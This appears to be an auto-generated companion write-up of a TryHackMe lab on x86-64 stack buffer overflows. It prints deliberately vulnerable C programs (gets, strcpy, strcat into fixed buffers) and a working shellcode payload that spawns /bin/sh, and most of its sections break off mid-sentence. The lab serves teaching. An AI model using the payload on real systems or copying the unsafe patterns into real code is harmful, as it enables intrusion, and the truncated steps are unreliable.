# Buffer Overflows

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14ECF384253CABB1`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Buffer Overflows.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Buffer%20Overflows.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room, we aim to explore simple stack buffer overflows(without any mitigations) on x86-64 linux programs. We will use radare2 (r2) to examine the memory layout. You are expected to be familiar with x86 and r2 for this room. https://github.com/radare/radare2 We have included a virtual machine with all the resources to ensure you have the correct environment and tools to follow along. To access the machine via SSH, use the following credentials: Username: user1 Password: <REDACTED_SECRET>

## Concept

In this room, we aim to explore simple stack buffer overflows(without any mitigations) on x86-64 linux programs. We will use radare2 (r2) to examine the memory layout. You are expected to be familiar with x86 and r2 for this room. https://github.com/radare/radare2 We have included a virtual machine with all the resources to ensure you have the correct environment and tools to follow along. To access the machine via SSH, use the following credentials: Username: user1 Password: <REDACTED_SECRET>

## Objective

Reproduce the documented solution for Buffer Overflows and recover the flag.

## Prerequisites

- Install: sudo apt install python3-pwntools

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- x86-64 Procedures
- Overwriting Variables
- Overwriting Function Pointers
- Buffer Overflows

## Tools

python, pwntools, gdb, file, radare2

## Phases

### analysis: x86-64 Procedures

A program would usually comprise of multiple functions and there needs to be a way of tracking which function has been called, and which data is passed from one function to another. The stack is a region of contiguous memory addresses and it is used to make it easy to transfer control and data between functions. The top of the stack is at the lowest memory address and the stack grows towards lower memory addresses. The most common operations of the stack are: Pushing: used to add data onto the s

Documented artifact:
int add(int a, int b){

   int new = a + b;

   return new;

}

int calc(int a, int b){

   int final = add(a, b);

   return final;

}

calc(4, 5)

### analysis: Overwriting Variables

Now that we’ve looked at all the background information, let’s explore how the overflows actually work. If you take a look at the overflow-1 folder, you’ll notice some C code with a binary program. Your goal is to change the value of the integer variable. From the C code you can see that the integer variable and character buffer have been allocated next to each other - since memory is allocated in contiguous bytes, you can assume that the integer variable and character buffer are allocated next

Documented artifact:
getting files

┌──(kali㉿kali)-[~/bufferoverflow/learn]
└─$ ls     
                                                                                                             
┌──(kali㉿kali)-[~/bufferoverflow/learn]
└─$ scp user1@{target_ip}:/home/user1/overflow-1/* .
user1@{target_ip}'s password: <REDACTED_SECRET>
int-overflow                                                               100% 8224    12.6KB/s   00:00    
int-overflow.c                                                             100%  291     0.5KB/s   00:00    
                                                                                                             
┌──(kali㉿kali)-[~/bufferoverflow/learn]
└─$ ls
int-overflow  int-overflow.c
                                                                                                             
┌──(kali㉿kali)-[~/bufferoverflow/learn]
└─$ scp user1@{target_ip}:/home/user1/overflow-2/* .
user1@{target_ip}'s password: 
<REDACTED_SECRET>

**Expected:** [user1@ip-10-10-69-210 ~]$ ls
overflow-1  overflow-2  overflow-3  overflow-4
[user1@ip-10-10-69-210 ~]$ cd overflow-1
[user1@ip-10-10-69-210 overflow-1]$ ls
int-overflow  int-overflow.c
[user1@ip-10-10-69-210 overflow-1]$ cat int-overflow.c
#include 
#include 
#include 

int main(int argc, char **argv)
{
  volatile int variable = 0;
  char buffer[14];

  gets(buffer);

  if(variable != 0) {
      printf("You have changed the value of the variable\n");
  } else {
      printf("Try again?\n");
  }
}
[user1@ip-10-10-69-210 overflow-1]$ ./int-overflow 
111
Try again?
[user1@ip-10-10-69-210 overflow-1]$ ./int-overflow 
1111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111111
...
[user1@ip-10-10-69-210 overflow-1]$ ./int-overflow 
123456789abcd
Try again?
[user1@ip-10-10-69-210 overflow-1]$ ./int-overflow 
1234567890abcd
Try again?
[user1@ip-10-10-69-210 overflow-1]$ ./in

### analysis: Overwriting Function Pointers

For this example, look at the overflow- 2 folder. Inside this folder, you’ll notice the following C code. Similar to the example above, data is read into a buffer using the gets function, but the variable above the buffer is not a pointer to a function. A pointer, like its name implies, is used to point to a memory location, and in this case the memory location is that of the normal function. The stack is laid out similar to the example above, but this time you have to find a way of invoking the

**Expected:** [user1@ip-10-10-69-210 overflow-2]$ gdb func-pointer
GNU gdb (GDB) Red Hat Enterprise Linux 8.0.1-30.amzn2.0.3
Copyright (C) 2017 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later 
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.  Type "show copying"
and "show warranty" for details.
This GDB was configured as "x86_64-redhat-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
.
Find the GDB manual and other documentation resources online at:
.
For help, type "help".
Type "apropos word" to search for commands related to "word"...
Reading symbols from func-pointer...(no debugging symbols found)...done.
(gdb) run
Starting program: /home/user1/overflow-2/func-pointer 
Missing separate debuginfos, use: debuginfo-install gl

### analysis: Buffer Overflows

For this example, look at overflow-3 folder. Inside this folder, you’ll find the following C code. This example will cover some of the more interesting, and useful things you can do with a buffer overflow. In the previous examples, we’ve seen that when a program takes users controlled input, it may not check the length, and thus a malicious user could overwrite values and actually change variables. In this example, in the copy_arg function we can see that the strcpy function is copying input fro

**Expected:** python2 -c "print('\x90' * 30 + '\x48\xb9\x2f\x62\x69\x6e\x2f\x73\x68\x11\x48\xc1\xe1\x08\x48\xc1\xe9\x08\x51\x48\x8d\x3c\x24\x48\x31\xd2\xb0\x3b\x0f\x05' + '\x41' * 60 + '\xef\xbe\xad\xde') | ./program_name "
...
[user1@ip-10-10-69-210 overflow-3]$ ./buffer-overflow $(python2 -c "print 'A'*158")
Here's a program that echo's out your input
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Segmentation fault

[user1@ip-10-10-69-210 overflow-3]$ ./buffer-overflow $(python2 -c "print '\x90' * 30 + '\x48\xb9\x2f\x62\x69\x6e\x2f\x73\x68\x11\x48\xc1\xe1\x08\x48\xc1\xe9\x08\x51\x48\x8d\x3c\x24\x48\x31\xd2\xb0\x3b\x0f\x05' + '\x41' * 60 + '\xef\xbe\xad\xde'")
Here's a program that echo's out your input
������������������������������H�/bin/shH�H�QH�
This is free s

### analysis: Buffer Overflow 2

Look at the overflow-4 folder. Try to use your newly learnt buffer overflow techniques for this binary file. wowanothertime!!* [[Phishing Emails 4]]

**Expected:** sh-4.2$ exit
exit
[user1@ip-10-10-69-210 overflow-3]$ cd ../overflow-4
[user1@ip-10-10-69-210 overflow-4]$ ls
buffer-overflow-2  buffer-overflow-2.c  secret.txt
[user1@ip-10-10-69-210 overflow-4]$ cat buffer-overflow-2.c
#include 
#include 

void concat_arg(char *string)
{
    char buffer[154] = "doggo";
    strcat(buffer, string);
    printf("new word is %s\n", buffer);
    return 0;
}

int main(int argc, char **argv)
{
    concat_arg(argv[1]);
}

[user1@ip-10-10-69-210 overflow-4]$ cat ../overflow-3/buffer-overflow.c
#include 
#include 

void copy_arg(char *string)
{
    char buffer[140];
    strcpy(buffer, string);
    printf("%s\n", buffer);
    return 0;
}

int main(int argc, char **argv)
{
    printf("Here's a program that echo's out your input\n");
    copy_arg(argv[1]);
}

let's do it again!
yep it's quite similar

[user1@ip-10-10-2-237 overflow-4]$ ls
buffer-overflow-2  buffer-overflow-2.c  secret.txt
[user1@ip-10-10-2-237 overflow-4]$ .

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Buffer Overflows.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Buffer%20Overflows.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
